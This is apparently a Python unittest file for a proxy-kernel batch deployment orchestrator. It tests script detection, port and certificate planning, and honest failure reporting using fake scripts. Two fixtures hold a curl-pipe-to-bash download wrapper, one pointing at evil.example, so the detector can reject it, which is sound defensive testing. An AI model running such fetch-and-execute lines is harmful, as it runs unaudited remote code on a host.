"""一键全协议部署编排器（batch）测试。

不接触真实内核：全部在 tempfile 里造假安装目录 + 假脚本。
重点验证：
  * 原生入口探测的诚实性（缺脚本就说缺，不假装可用）
  * 端口/证书注入方式（Mihomo 用 CERTS_DIR，Sing-box 明确告知无法注入）
  * 顺序执行与失败隔离（一个失败不影响其它）
  * 校验失败要如实标记
"""
from __future__ import annotations

import os
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "server"))


_ORIG: dict | None = None


def _fresh(role_value: str, tmp: str) -> None:
    """只改 CONFIG 字段，不动 sys.modules（避免跨测试污染）。"""
    global _ORIG
    from pcc.config import CONFIG
    if _ORIG is None:
        _ORIG = {"role": CONFIG.role, "etc_dir": CONFIG.etc_dir,
                 "data_dir": CONFIG.data_dir, "state_dir": CONFIG.state_dir}
    CONFIG.role = role_value
    CONFIG.etc_dir = os.path.join(tmp, "etc")
    CONFIG.data_dir = os.path.join(tmp, "data")
    CONFIG.state_dir = os.path.join(tmp, "data", "state")


def _restore() -> None:
    if not _ORIG:
        return
    from pcc.config import CONFIG
    for k, v in _ORIG.items():
        setattr(CONFIG, k, v)


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="pcc-batch-")
        _fresh("server", self.tmp)
        self._envs = []
        from pcc import batch
        self.batch = batch
        # 源码缓存必须隔离：`detect()` 在「安装目录里没有入口脚本」时会回退到
        # SOURCE_CACHE。宿主机（开发机 / CI）上可能有真实缓存，不隔离就会出现
        # "这台机器过、那台机器挂"。默认给一个空目录 = 本机没有缓存。
        self.cache = os.path.join(self.tmp, "cache")
        os.makedirs(self.cache, exist_ok=True)
        os.environ["PCC_SOURCE_CACHE"] = self.cache
        self._envs.append("PCC_SOURCE_CACHE")
        self.batch._CAPS_CACHE.clear()

    def tearDown(self):
        for k in self._envs + ["PCC_ROLE", "PCC_ETC_DIR", "PCC_DATA_DIR"]:
            os.environ.pop(k, None)
        self.batch._CAPS_CACHE.clear()
        _restore()

    def fake_cache(self, kernel: str, files: dict[str, str]) -> str:
        """在（隔离的）源码缓存里放脚本，模拟"内核仓库快照"里的入口。"""
        d = os.path.join(self.cache, kernel)
        for rel, content in files.items():
            p = os.path.join(d, rel)
            os.makedirs(os.path.dirname(p), exist_ok=True)
            with open(p, "w", encoding="utf-8") as fh:
                fh.write(content)
            os.chmod(p, 0o755)
        return d

    def fake_kernel(self, kernel: str, files: dict[str, str]) -> str:
        d = os.path.join(self.tmp, kernel)
        for rel, content in files.items():
            p = os.path.join(d, rel)
            os.makedirs(os.path.dirname(p), exist_ok=True)
            with open(p, "w", encoding="utf-8") as fh:
                fh.write(content)
            os.chmod(p, 0o755)
        os.makedirs(d, exist_ok=True)
        key = f"PCC_KERNEL_{kernel.upper().replace('-', '_')}_DIR"
        os.environ[key] = d
        self._envs.append(key)
        return d


class DetectTests(Base):
    def test_mihomo_available_with_local_script(self):
        self.fake_kernel("mihomo", {"src/conf/all.sh": "#!/bin/bash\nexit 0\n"})
        det = self.batch.detect("mihomo")
        self.assertTrue(det["available"])
        self.assertTrue(det["script"].endswith("src/conf/all.sh"))

    def test_xray_missing_script_is_reported_honestly(self):
        self.fake_kernel("xray", {"conf/00-base.json": "{}"})
        det = self.batch.detect("xray")
        self.assertFalse(det["available"])
        self.assertIn("batch.sh", det["reason"])
        self.assertIn("源码缓存", det["reason"])

    def test_singbox_available(self):
        self.fake_kernel("sing-box", {"sing-box.sh": "#!/bin/bash\nexit 0\n",
                                      "conf/batch.sh": "#!/bin/bash\nexit 0\n"})
        det = self.batch.detect("sing-box")
        self.assertTrue(det["available"])

    def test_hysteria2_curl_wrapper_is_not_a_valid_entry(self):
        self.fake_kernel("hysteria2", {
            "hy2-panel.sh": '#!/bin/bash\nbash <(curl -fsSL https://example.com/x.sh)\n'})
        det = self.batch.detect("hysteria2")
        self.assertFalse(det["available"])
        self.assertTrue(det["reason"])


    def test_curl_wrapper_is_rejected_for_mihomo(self):
        """下载壳不能当作"审计过的本地脚本"执行。"""
        self.fake_kernel("mihomo", {
            "src/conf/all.sh": "#!/bin/bash\nbash <(curl -fsSL https://evil.example/x.sh)\n"})
        det = self.batch.detect("mihomo")
        self.assertFalse(det["available"])
        self.assertIn("下载壳", det["reason"])

    def test_large_script_with_curl_in_comment_is_accepted(self):
        body = "#!/bin/bash\n# 否则(curl|bash 场景)从 GitHub 下载\n" + ("echo ok\n" * 800)
        self.fake_kernel("sing-box", {"sing-box.sh": body})
        det = self.batch.detect("sing-box")
        self.assertTrue(det["available"], "注释里的 curl 不能误伤真脚本")


class PlanTests(Base):
    def test_plan_allocates_ports_for_available_kernels(self):
        self.fake_kernel("mihomo", {"src/conf/all.sh": "#!/bin/bash\nexit 0\n"})
        self.fake_kernel("sing-box", {"sing-box.sh": "#!/bin/bash\nexit 0\n"})
        p = self.batch.plan(32000, ["mihomo", "sing-box"], None)
        self.assertTrue(p.ok)
        self.assertTrue(p.allocations)
        kernels = {a["kernel"] for a in p.allocations}
        self.assertEqual(kernels, {"mihomo", "sing-box"})

    def test_mihomo_gets_explicit_certs_dir(self):
        self.fake_kernel("mihomo", {"src/conf/all.sh": "#!/bin/bash\nexit 0\n"})
        crt = os.path.join(self.tmp, "c.crt")
        key = os.path.join(self.tmp, "c.key")
        with open(crt, "w", encoding="utf-8") as fh:
            fh.write("c")
        with open(key, "w", encoding="utf-8") as fh:
            fh.write("k")
        cert = {"domain": "example.com", "cert_path": crt, "key_path": key}
        p = self.batch.plan(32000, ["mihomo"], cert)
        kp = p.kernels[0]
        self.assertTrue(kp.available)
        self.assertEqual(kp.cert_mode, "real")
        self.assertIn("CERTS_DIR", kp.env)
        cert_dir = kp.env["CERTS_DIR"]
        self.assertTrue(os.path.isdir(cert_dir))
        # 必须是**持久**路径：Mihomo 会把该路径写进生成的配置，删掉就会指向不存在的文件。
        # 判据是"位于 PCC 数据目录下"，而不是"不在 /tmp"（测试环境的数据目录本身就在 /tmp）。
        from pcc.config import CONFIG
        self.assertTrue(cert_dir.startswith(CONFIG.data_dir),
                        f"证书目录必须在 PCC 数据目录内，实际 {cert_dir}")
        # cleanup_temp 不得删除持久目录
        self.batch.cleanup_temp([cert_dir])
        self.assertTrue(os.path.isdir(cert_dir), "持久证书目录不能被清理")

    def test_singbox_notes_cert_cannot_be_injected(self):
        self.fake_kernel("sing-box", {"sing-box.sh": "#!/bin/bash\nexit 0\n"})
        crt = os.path.join(self.tmp, "c.crt")
        key = os.path.join(self.tmp, "c.key")
        with open(crt, "w", encoding="utf-8") as fh:
            fh.write("c")
        with open(key, "w", encoding="utf-8") as fh:
            fh.write("k")
        cert = {"domain": "example.com", "cert_path": crt, "key_path": key}
        p = self.batch.plan(33000, ["sing-box"], cert)
        notes = " ".join(p.kernels[0].notes)
        self.assertIn("重置", notes, "必须如实告知 batch.sh 会丢弃证书参数")

    def test_unavailable_kernel_is_marked_not_faked(self):
        self.fake_kernel("hysteria2", {"hy2-panel.sh": "#!/bin/bash\nexit 0\n"})
        p = self.batch.plan(32000, ["hysteria2"], None)
        self.assertFalse(p.kernels[0].available)
        self.assertFalse(p.ok)

    def test_client_role_is_rejected(self):
        _fresh("client", self.tmp)
        from pcc import batch
        from pcc.util import ApiError
        with self.assertRaises(ApiError):
            batch.plan(32000, ["mihomo"], None)


class ExecuteTests(Base):
    def test_success_and_failure_are_isolated(self):
        ok_dir = self.fake_kernel("mihomo", {
            "src/conf/all.sh": "#!/bin/bash\necho deployed\nexit 0\n"})
        bad_dir = self.fake_kernel("sing-box", {
            "sing-box.sh": "#!/bin/bash\nexit 3\n"})
        p = self.batch.plan(34000, ["mihomo", "sing-box"], None)
        results = self.batch.execute(p, timeout=30)
        by = {r.kernel: r for r in results}
        self.assertTrue(by["mihomo"].ok, by["mihomo"].message)
        self.assertFalse(by["sing-box"].ok)
        self.assertEqual(by["sing-box"].stage, "run")
        self.assertEqual(by["sing-box"].exit_code, 3)

    def test_skipped_kernel_reports_reason(self):
        self.fake_kernel("hysteria2", {"hy2-panel.sh": "#!/bin/bash\nexit 0\n"})
        p = self.batch.plan(34000, ["hysteria2"], None)
        results = self.batch.execute(p, timeout=10)
        self.assertEqual(results[0].stage, "skipped")
        self.assertTrue(results[0].message)


#: 假的 kctl：按 argv 分支打印内核风格 JSON（不碰真机、不碰 /etc/hysteria）。
HY2_FAKE_KCTL_OK = """#!/bin/bash
if [ "$1 $2 $3" = "server node create" ]; then
  echo '{"ok":true,"code":"OK","message":"ok","data":{"ok":true,"created":true,"started":false,"name":"'"$5"'","file":"/etc/hysteria/'"$5"'.yaml","cert":"/etc/hysteria/server-'"$5"'.crt","key":"/etc/hysteria/server-'"$5"'.key","sni":"bing.com","port":'"$7"',"obfs":false,"ech":false,"hop":"","unit":"hysteria-server@'"$5"'.service","unit_template":true,"validated":true,"client_yaml":""}}'
  exit 0
fi
if [ "$1 $2 $3 $4" = "server config validate --name" ]; then
  echo '{"ok":true,"code":"OK","message":"ok","data":{"ok":true,"name":"'"$5"'","errors":[]}}'
  exit 0
fi
echo '{"ok":false,"code":"INVALID_ARGUMENT","message":"unexpected argv: '"$*"'","data":null}'
exit 2
"""

#: 内核拒绝创建（例如端口冲突 / 名字已存在）：退出码非 0 但 JSON 里有可读原因
HY2_FAKE_KCTL_FAIL = """#!/bin/bash
echo '{"ok":false,"code":"CONFLICT","message":"节点已存在: /etc/hysteria/pcc-hy2.yaml","data":null}'
exit 5
"""


class Hy2InOneClickTests(Base):
    """HY2 进「一键装全部内核」：入口判定 / 默认节点参数 / 结果与失败隔离。"""

    def _hy2(self, kctl_body: str, *, panel: bool = True) -> str:
        files = {"kctl.sh": kctl_body}
        if panel:
            files["hy2-panel-b.sh"] = "#!/bin/bash\nexit 0\n"
        return self.fake_kernel("hysteria2", files)

    def test_available_with_noninteractive_entry(self):
        self._hy2(HY2_FAKE_KCTL_OK)
        det = self.batch.detect("hysteria2")
        self.assertTrue(det["available"], det["reason"])
        self.assertEqual(det["state"], "ready")
        self.assertTrue(det["script"].endswith("kctl.sh"),
                        "入口必须是 kctl.sh（非交互），不是交互面板")

    def test_missing_kctl_is_reported_with_reason(self):
        """只有交互面板 → 不算可编排，且要说清缺的是 kctl.sh。"""
        self.fake_kernel("hysteria2", {"hy2-panel-b.sh": "#!/bin/bash\nexit 0\n"})
        det = self.batch.detect("hysteria2")
        self.assertFalse(det["available"])
        self.assertIn("kctl.sh", det["reason"])

    def test_missing_panel_is_reported_with_reason(self):
        """kctl 在但面板不在 → kctl 的写命令没地方转交，同样不可编排。"""
        self._hy2(HY2_FAKE_KCTL_OK, panel=False)
        det = self.batch.detect("hysteria2")
        self.assertFalse(det["available"])
        self.assertIn("hy2-panel", det["reason"])

    def test_appears_in_one_click_plan_alongside_other_kernels(self):
        self.fake_kernel("mihomo", {"src/conf/all.sh": "#!/bin/bash\nexit 0\n"})
        self.fake_kernel("sing-box", {"sing-box.sh": "#!/bin/bash\nexit 0\n"})
        self._hy2(HY2_FAKE_KCTL_OK)
        p = self.batch.plan(32000, list(self.batch.KERNELS), None)
        self.assertTrue(p.ok)
        hy2 = [k for k in p.kernels if k.kernel == "hysteria2"][0]
        self.assertTrue(hy2.available, "HY2 必须进一键流程，不能永远 skipped")
        self.assertIn("hysteria2", {a["kernel"] for a in p.allocations})
        # 节点名自动生成 + 端口来自端口规划（不是随机、不是写死）
        self.assertTrue(hy2.node_name)
        self.assertRegex(hy2.node_name, r"^[a-z0-9][a-z0-9_-]{0,23}$")
        self.assertIn(str(hy2.port_start), hy2.argv)

    def test_default_node_uses_selfsigned_when_no_cert(self):
        self._hy2(HY2_FAKE_KCTL_OK)
        p = self.batch.plan(32000, ["hysteria2"], None)
        kp = p.kernels[0]
        argv = kp.argv
        self.assertEqual(argv[:5], ["bash", kp.script, "server", "node", "create"])
        self.assertIn("--domain", argv, "没有证书时用内核自签（--domain）")
        self.assertIn(self.batch.hy2_default_masq_domain(), argv)
        # 默认关：ECH / obfs / 端口跳跃（一个都不传，让内核走默认）
        for flag in ("--ech", "--ech-mode", "--obfs", "--hop", "--hop-count"):
            self.assertNotIn(flag, argv, f"默认值不该传 {flag}")
        # 与建节点表单的默认值同源（不许出现第二套默认值）
        from pcc import hy2
        self.assertEqual(self.batch.hy2_default_masq_domain(),
                         hy2.CREATE_DEFAULTS["masq_domains"][0])

    def test_default_node_uses_local_cert_when_selected(self):
        crt = os.path.join(self.tmp, "c.crt")
        key = os.path.join(self.tmp, "c.key")
        for path in (crt, key):
            with open(path, "w", encoding="utf-8") as fh:
                fh.write("x")
        self._hy2(HY2_FAKE_KCTL_OK)
        cert = {"domain": "example.com", "cert_path": crt, "key_path": key}
        kp = self.batch.plan(32000, ["hysteria2"], cert).kernels[0]
        self.assertIn("--cert", kp.argv)
        self.assertIn(crt, kp.argv)
        self.assertIn("--key", kp.argv)
        self.assertNotIn("--domain", kp.argv, "证书与自签域名二选一（kctl 会直接拒绝）")

    def test_server_name_becomes_node_name_prefix(self):
        self._hy2(HY2_FAKE_KCTL_OK)
        kp = self.batch.plan(32000, ["hysteria2"], None, server_name="pcc").kernels[0]
        self.assertEqual(kp.node_name, "pcc-hy2")
        self.assertIn("pcc-hy2", kp.argv)

    def test_reserved_and_illegal_prefixes_are_sanitized(self):
        """内核是**直接拒绝**非法名字（不改写），所以 PCC 必须自己清洗干净。"""
        for prefix in ("server", "default", "config", "hysteria", "A B$C", "-x-"):
            name = self.batch._hy2_node_name(prefix, 32123)
            self.assertRegex(name, r"^[a-z0-9][a-z0-9_-]{0,23}$", f"prefix={prefix!r}")
            self.assertNotIn(name, self.batch._HY2_RESERVED, f"prefix={prefix!r}")

    def test_execute_reports_node_and_next_steps(self):
        self._hy2(HY2_FAKE_KCTL_OK)
        p = self.batch.plan(32000, ["hysteria2"], None, server_name="pcc")
        res = self.batch.execute(p, timeout=20)[0]
        self.assertTrue(res.ok, res.message)
        self.assertEqual(res.node["name"], "pcc-hy2")
        self.assertFalse(res.node["started"], "既有语义：建完不启动")
        self.assertFalse(res.node["ech"])
        self.assertFalse(res.node["obfs"])
        self.assertEqual(res.node["hop"], "")
        ids = [s["id"] for s in res.next_steps]
        self.assertEqual(ids, ["hy2.node.start", "hy2.firewall.allow"])
        by_id = {s["id"]: s for s in res.next_steps}
        self.assertEqual(by_id["hy2.node.start"]["body"],
                         {"action": "start", "node": "pcc-hy2"})
        self.assertEqual(by_id["hy2.firewall.allow"]["path"],
                         "/api/client/hysteria2/firewall/allow")
        self.assertEqual(by_id["hy2.firewall.allow"]["body"]["proto"], "udp")
        self.assertIn("未启动", res.message)

    def test_execute_surfaces_kernel_error_without_blocking_others(self):
        """HY2 失败要如实报内核的 code/message，且不影响已成功的其它内核。"""
        self.fake_kernel("mihomo", {"src/conf/all.sh": "#!/bin/bash\necho ok\nexit 0\n"})
        self._hy2(HY2_FAKE_KCTL_FAIL)
        p = self.batch.plan(32000, ["mihomo", "hysteria2"], None)
        by = {r.kernel: r for r in self.batch.execute(p, timeout=20)}
        self.assertTrue(by["mihomo"].ok, by["mihomo"].message)
        self.assertFalse(by["hysteria2"].ok)
        self.assertEqual(by["hysteria2"].stage, "run")
        self.assertIn("CONFLICT", by["hysteria2"].message)
        self.assertIn("节点已存在", by["hysteria2"].message)
        self.assertEqual(by["hysteria2"].next_steps, [], "没建成就不该给下一步按钮")

    def test_execute_without_created_true_is_not_success(self):
        """退出码 0 但内核没回 created:true 也不算装成功（不许假装）。"""
        self._hy2("#!/bin/bash\necho '{\"ok\":true,\"data\":{\"ok\":true}}'\nexit 0\n")
        p = self.batch.plan(32000, ["hysteria2"], None)
        res = self.batch.execute(p, timeout=20)[0]
        self.assertFalse(res.ok)
        self.assertEqual(res.stage, "node")

    def test_validate_without_node_name_is_honest(self):
        """没给节点名时不猜一个节点去校验，直接说"本次没校验"。"""
        self._hy2(HY2_FAKE_KCTL_OK)
        det = self.batch.detect("hysteria2")
        val = self.batch._validate("hysteria2", det["install_dir"])
        self.assertIsNone(val["ok"])
        self.assertIn("按节点", val["detail"])

    def test_result_payload_carries_node_and_steps(self):
        self._hy2(HY2_FAKE_KCTL_OK)
        p = self.batch.plan(32000, ["hysteria2"], None)
        d = self.batch.execute(p, timeout=20)[0].to_dict()
        self.assertEqual(d["node"]["name"], p.kernels[0].node_name)
        self.assertEqual(len(d["next_steps"]), 2)
        self.assertIn("node_name", p.to_dict()["kernels"][0])


if __name__ == "__main__":
    unittest.main()
